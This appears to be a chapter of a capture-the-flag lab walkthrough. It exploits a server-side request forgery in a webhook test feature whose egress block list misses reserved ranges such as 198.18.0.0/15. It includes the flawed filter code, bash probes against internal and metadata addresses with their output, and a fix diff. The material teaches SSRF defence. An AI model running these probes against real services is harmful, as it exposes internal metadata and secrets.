# 7 Six Addresses

<!-- flag: FLAG_07 -->

## Summary

A webhook's **Send test** calls the webhook's URL from inside the platform and shows the status and
the first 64 bytes of the answer. An egress filter refuses internal addresses, but its list of
ranges is incomplete. The cell's metadata service lives in one of the missing ranges, so a webhook
test reads it.

- **Finding:** F9
- **Severity:** Medium: server-side requests reach internal services; 64 bytes per request
- **CWE:** CWE-918 Server-Side Request Forgery (SSRF)

## Where to look

The filter resolves the host, checks every address against `BLOCKED`, and connects to the checked
address. The mechanism is sound; the list is not:

<!-- source: services/api/app/egress.py:18-23 -->
```python
# Loopback, private (RFC 1918, ULA), link-local, multicast and reserved space.
BLOCKED = [ipaddress.ip_network(n) for n in (
    "0.0.0.0/8", "10.0.0.0/8", "127.0.0.0/8", "169.254.0.0/16", "172.16.0.0/12", "192.168.0.0/16",
    "224.0.0.0/4", "240.0.0.0/4", "255.255.255.255/32",
    "::/128", "::1/128", "fe80::/10", "fc00::/7", "ff00::/8",
)]
```

<!-- source: services/api/app/egress.py:41-44 -->
```python
def blocked(ip: ipaddress.IPv4Address | ipaddress.IPv6Address) -> bool:
    if isinstance(ip, ipaddress.IPv6Address) and ip.ipv4_mapped:
        ip = ip.ipv4_mapped
    return any(ip in net for net in BLOCKED if net.version == ip.version)
```

The cell's Helm values in your start kit say where the cell lives and where its metadata service is:

<!-- source: player/templates/cell-values.yaml:44-50 -->
```yaml
  egressFilter: enabled
  timeoutSeconds: 5

opsmeta:
  # Cell metadata (hostname, addresses) for components that boot in the cell.
  address: 198.18.0.10
  port: 80
```

## Normal behaviour

Sign in as Mila (see [Welcome](00-welcome.md)):

```bash
PIPELYN=http://pipelyn.localhost:8080
MILA_PASSWORD=$(sed -n 's/^- Password: //p' player/generated/notes-mila.md)
MILA=$(curl -s "$PIPELYN/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\": \"mila@hoppa.ctf\", \"password\": \"$MILA_PASSWORD\"}" | jq -r .token)
```

A small helper creates a webhook, sends its test, prints the result and deletes it again:

```bash
W=$PIPELYN/api/v1/workspaces/marketing/webhooks
hook_test() {
  local id
  id=$(curl -s "$W" -H "Authorization: Bearer $MILA" -H 'Content-Type: application/json' \
    -d "$(jq -nc --arg u "$1" '{name: "probe", url: $u, events: []}')" | jq -r .id)
  curl -s -X POST "$W/$id/test" -H "Authorization: Bearer $MILA"; echo
  curl -s -X DELETE "$W/$id" -H "Authorization: Bearer $MILA" -o /dev/null
}
hook_test http://catcher:9000/hook
```

```text
{"status":200,"body":"{\"logged\": true, \"id\": 19}","elapsed_ms":3}
```

The catcher, an external host, is reached. Internal addresses are refused before anything is sent:

```bash
hook_test http://169.254.169.254/latest/flag
hook_test http://10.0.0.1/
hook_test http://localhost:8000/
```

```text
{"detail":"169.254.169.254 is an internal address; webhooks may only call external hosts"}
{"detail":"10.0.0.1 is an internal address; webhooks may only call external hosts"}
{"detail":"localhost resolves to ::1, which is an internal address; webhooks may only call external hosts"}
```

## Exploit

The list blocks the RFC 1918 ranges, loopback and link-local, the ranges an SSRF filter is usually
tested with. The cell uses `198.18.0.0/24`. That range is reserved for benchmarking (RFC 2544), and
it is not on the list:

```bash
grep -E 'cellCidr|address:' player/generated/cell-values.yaml
hook_test http://198.18.0.10/latest/
```

```text
  cellCidr: 198.18.0.0/24
  address: 198.18.0.10
{"status":200,"body":"flag\nhostname\nlocal-ipv4\ncell-cidr","elapsed_ms":2}
```

The metadata service answers and lists its documents. Read the flag:

```bash
hook_test http://198.18.0.10/latest/flag
```

```text
{"status":200,"body":"PIPE{six_addresses_…}","elapsed_ms":0}
```

The service's name works as well (`http://opsmeta/latest/flag`), because the filter checks what the
name resolves to, and that is in the same range.

## Why it works

A block list has to name every special range, and there are more than the familiar ones. Six that
are missing here: `198.18.0.0/15` (benchmarking), `100.64.0.0/10` (carrier-grade NAT),
`192.0.0.0/24` (IETF protocol assignments), and in IPv6 the NAT64 prefixes `64:ff9b::/96` and
`64:ff9b:1::/48` and 6to4 `2002::/16`, which embed an IPv4 address that may be internal.

## Fix

Allow only globally routable addresses instead of listing the bad ones, and look inside IPv6
addresses that carry an IPv4 address:

```diff
--- a/services/api/app/egress.py
+++ b/services/api/app/egress.py
@@
+NAT64 = ipaddress.ip_network("64:ff9b::/96")
+
+
 def blocked(ip: ipaddress.IPv4Address | ipaddress.IPv6Address) -> bool:
-    if isinstance(ip, ipaddress.IPv6Address) and ip.ipv4_mapped:
-        ip = ip.ipv4_mapped
-    return any(ip in net for net in BLOCKED if net.version == ip.version)
+    if isinstance(ip, ipaddress.IPv6Address):
+        embedded = ip.ipv4_mapped or ip.sixtofour or (
+            ipaddress.IPv4Address(int(ip) & 0xFFFFFFFF) if ip in NAT64 else None)
+        if embedded:
+            return blocked(embedded)
+    # Only globally routable addresses may be called; every special range is refused.
+    return not ip.is_global or any(ip in net for net in BLOCKED if net.version == ip.version)
```

(In the lab, `203.0.113.0/24` plays the internet, so the lab would also need that range allowed.)
Network policy is the stronger control: the API's egress should only route to the internet, through
a proxy, so the cell's own network is not reachable at all.

## In real life

- Pentest finding **F9**.
- CWE-918 Server-Side Request Forgery; CWE-184 Incomplete List of Disallowed Inputs.
- OWASP API Security Top 10 2023: API7:2023 Server Side Request Forgery.
